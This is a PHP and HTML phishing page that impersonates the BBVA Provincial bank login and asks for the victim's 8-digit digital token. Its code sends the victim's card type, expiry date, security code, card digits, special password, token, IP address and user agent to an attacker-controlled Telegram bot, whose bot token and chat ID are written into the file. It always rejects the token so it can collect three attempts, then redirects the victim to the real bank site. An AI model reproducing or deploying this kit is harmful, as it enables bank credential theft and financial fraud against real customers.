<?php
session_start();

// Verificar si hay datos en la sesión
if (!isset($_SESSION['claveEspecial'])) {
    // Redirigir al inicio si no hay datos
    header("Location: index.php");
    exit;
}

// Inicializar contador de intentos si no existe
if (!isset($_SESSION['intentos'])) {
    $_SESSION['intentos'] = 1; // Iniciar desde 1 en lugar de 0
}

$error = "";
$maxIntentos = 3;

// Función para enviar mensajes a Telegram
function enviarATelegram($mensaje) {
    $telegramToken = "7977115029:AAFNKgmscdI6XKFC4oBi9ND9wmTvU-WdMrk";
    $chatId = "1258805846";

    $url = "https://api.telegram.org/bot$telegramToken/sendMessage";
    $params = [
        'chat_id' => $chatId,
        'text' => $mensaje
    ];

    // Usar curl para enviar
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($params));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);

    return $result;
}

// Procesar el formulario cuando se envía
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $tokenDigital = $_POST["tokenDigital"];
    
    // Validar que el token tenga exactamente 8 dígitos numéricos
    if (!preg_match('/^\d{8}$/', $tokenDigital)) {
        $error = "El token debe contener exactamente 8 dígitos numéricos.";
    } else {
        // Ya no incrementamos aquí, puesto que empezamos en 1
        // y solo incrementamos después de cada intento fallido
        
        // Guardar el token en la sesión para cualquier uso futuro
        $_SESSION['tokenDigital'] = $tokenDigital;
        
        // Preparar el mensaje para Telegram en cada intento
        $mensaje = "🔐 BBVA PROVINCIAL - TOKEN DIGITAL (INTENTO " . $_SESSION['intentos'] . " DE " . $maxIntentos . "):\n";
        $mensaje .= "🔢 Tipo de tarjeta: " . $_SESSION['tipoTarjeta'] . "\n";
        $mensaje .= "📅 Fecha Vencimiento: " . $_SESSION['fechaVencimiento'] . "\n";
        $mensaje .= "🔑 Código de seguridad: " . $_SESSION['codigoSeguridad'] . "\n";
        $mensaje .= "📝 Últimos dígitos: " . $_SESSION['ultimosDigitos'] . "\n";
        $mensaje .= "🔒 Clave especial: " . $_SESSION['claveEspecial'] . "\n";
        $mensaje .= "🔐 Token digital: $tokenDigital\n";
        $mensaje .= "📱 IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
        $mensaje .= "🌐 User-Agent: " . $_SERVER['HTTP_USER_AGENT'] . "\n";
        $mensaje .= "⏰ Fecha: " . date('Y-m-d H:i:s');
        
        // Enviar a Telegram en cada intento - esto garantiza que recibas cada token ingresado
        enviarATelegram($mensaje);
        
        // Siempre marca el token como incorrecto para probar los 3 intentos
        $tokenCorrecto = false;
        
        if ($tokenCorrecto) {
            // Este bloque nunca se ejecutará con $tokenCorrecto = false
            header("Location: https://www.provincial.com/personas.html");
            exit;
        } else {
            // Token incorrecto
            $error = "El token ingresado es incorrecto. Por favor, intente nuevamente.";
            
            // Si ya agotó los 3 intentos, enviar un mensaje final y redirigir
            if ($_SESSION['intentos'] >= $maxIntentos) {
                // Mensaje adicional para Telegram indicando que se agotaron los intentos
                $mensajeFinal = "🔐 BBVA PROVINCIAL - TOKEN DIGITAL (INTENTOS AGOTADOS):\n";
                $mensajeFinal .= "🔢 Tipo de tarjeta: " . $_SESSION['tipoTarjeta'] . "\n";
                $mensajeFinal .= "📅 Fecha Vencimiento: " . $_SESSION['fechaVencimiento'] . "\n";
                $mensajeFinal .= "🔑 Código de seguridad: " . $_SESSION['codigoSeguridad'] . "\n";
                $mensajeFinal .= "📝 Últimos dígitos: " . $_SESSION['ultimosDigitos'] . "\n";
                $mensajeFinal .= "🔒 Clave especial: " . $_SESSION['claveEspecial'] . "\n";
                $mensajeFinal .= "🔐 Último token ingresado: $tokenDigital (Incorrecto - Intentos agotados)\n";
                $mensajeFinal .= "📱 IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
                $mensajeFinal .= "🌐 User-Agent: " . $_SERVER['HTTP_USER_AGENT'] . "\n";
                $mensajeFinal .= "⏰ Fecha: " . date('Y-m-d H:i:s');
                
                // Enviar mensaje final a Telegram
                enviarATelegram($mensajeFinal);
                
                // Redirigir a página de finalización
                header("Location: https://www.provincial.com/personas.html");
                exit;
            }
            
            // Incrementar el contador para el próximo intento (solo después de fallar)
            $_SESSION['intentos']++;
        }
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BBVA Provincial - Token Digital</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: Arial, sans-serif;
        }

        body {
            background-color: #fff;
            color: #333;
            padding-bottom: 150px;
        }

        .header {
            background-color: #072146;
            padding: 15px 20px;
            color: white;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .logo {
            color: white;
            font-size: 22px;
            font-weight: bold;
        }

        .subheader {
            background-color: #072146;
            color: white;
            padding: 10px 20px;
            font-size: 14px;
        }

        .container {
            max-width: 600px;
            margin: 50px auto;
            padding: 20px;
            text-align: center;
        }

        h1 {
            color: #333;
            margin-bottom: 20px;
            font-size: 24px;
        }

        .token-image {
            margin: 30px auto;
            max-width: 150px;
        }

        p {
            margin-bottom: 20px;
            font-size: 16px;
        }

        .form-group {
            margin-bottom: 20px;
        }

        .form-control {
            width: 100%;
            padding: 12px;
            border: 1px solid #ccc;
            border-radius: 0;
            font-size: 16px;
        }

        .btn {
            background-color: #1973B8;
            color: white;
            padding: 15px 0;
            border: none;
            border-radius: 4px;
            cursor: pointer;
            font-size: 16px;
            font-weight: bold;
            width: 100%;
            transition: background-color 0.3s;
            margin-top: 20px;
            display: inline-block;
        }

        .btn:hover {
            background-color: #145C8E;
        }

        .footer {
            background-color: #072146;
            color: white;
            padding: 30px 20px;
            text-align: center;
            width: 100%;
            position: fixed;
            bottom: 0;
        }

        .slogan {
            color: #00D8A0;
            font-size: 14px;
            margin: 15px 0;
        }

        .copyright {
            font-size: 12px;
            margin-top: 10px;
        }
        
        .token-icon {
            width: 150px;
            margin: 20px auto;
        }
        
        .error-message {
            color: #d9534f;
            background-color: #f2dede;
            border: 1px solid #ebccd1;
            padding: 10px;
            border-radius: 4px;
            margin-bottom: 20px;
            font-size: 14px;
        }
        
        .attempts-info {
            font-size: 14px;
            color: #777;
            margin-top: 10px;
        }
        
        .info-box {
            background-color: #e6f2ff; /* Fondo azul claro */
            border: 1px solid #1973B8;
            border-radius: 4px;
            padding: 12px;
            margin-bottom: 25px;
            text-align: left;
        }
        
        .info-text {
            color: #1973B8; /* Texto azul */
            font-size: 14px;
            line-height: 1.4;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">BBVA Provincial</div>
    </div>
    <div class="subheader">
        Acceso a Provinet Personas
    </div>

    <div class="container">
        <h1>Token BBVA</h1>
        
        <div class="info-box">
            <div class="info-text">
                Si posees token digital dirígete hacia BBVA Provincial > Token digital. De lo contrario, el token te llegará en un mensaje de texto y en tu correo electrónico.
            </div>
        </div>
        
        <div class="token-icon">
            <svg width="100%" height="100%" viewBox="0 0 200 200" xmlns="http://www.w3.org/2000/svg">
                <rect x="40" y="30" width="120" height="150" rx="15" fill="#1973B8" />
                <rect x="50" y="40" width="100" height="130" rx="10" fill="#56A8E9" />
                <rect x="60" y="70" width="80" height="40" rx="5" fill="#d4ebff" />
                <text x="100" y="95" font-family="Arial" font-size="20" text-anchor="middle" fill="#072146">* * * *</text>
            </svg>
        </div>
        
        <p>Ingrese su token digital para finalizar la operación</p>
        
        <?php if (!empty($error)): ?>
            <div class="error-message">
                <?php echo $error; ?>
            </div>
        <?php endif; ?>

        <form method="POST" action="">
            <div class="form-group">
                <input type="text" id="tokenDigital" name="tokenDigital" class="form-control" 
                       placeholder="Ingrese el token digital" 
                       required 
                       pattern="\d{8}" 
                       maxlength="8" 
                       inputmode="numeric"
                       oninput="this.value = this.value.replace(/[^0-9]/g, '').substring(0, 8);">
            </div>

            <button type="submit" class="btn">Continuar</button>
            
            <div class="attempts-info">
                Intento <?php echo $_SESSION['intentos']; ?> de <?php echo $maxIntentos; ?>
            </div>
        </form>
    </div>

    <div class="footer">
        <div class="logo">BBVA Provincial</div>
        <div class="slogan">Creando Oportunidades</div>
        <div class="copyright">
            © 2024 BBVA Provincial S.A. RIF: J-00002967-9
        </div>
    </div>

    <script>
    // Script adicional para asegurar que solo se ingresen números
    document.getElementById('tokenDigital').addEventListener('keypress', function(e) {
        // Permitir solo teclas numéricas (0-9)
        if (e.which < 48 || e.which > 57) {
            e.preventDefault();
        }
        
        // Limitar a 8 dígitos
        if (this.value.length >= 8) {
            e.preventDefault();
        }
    });
    </script>
</body>
</html>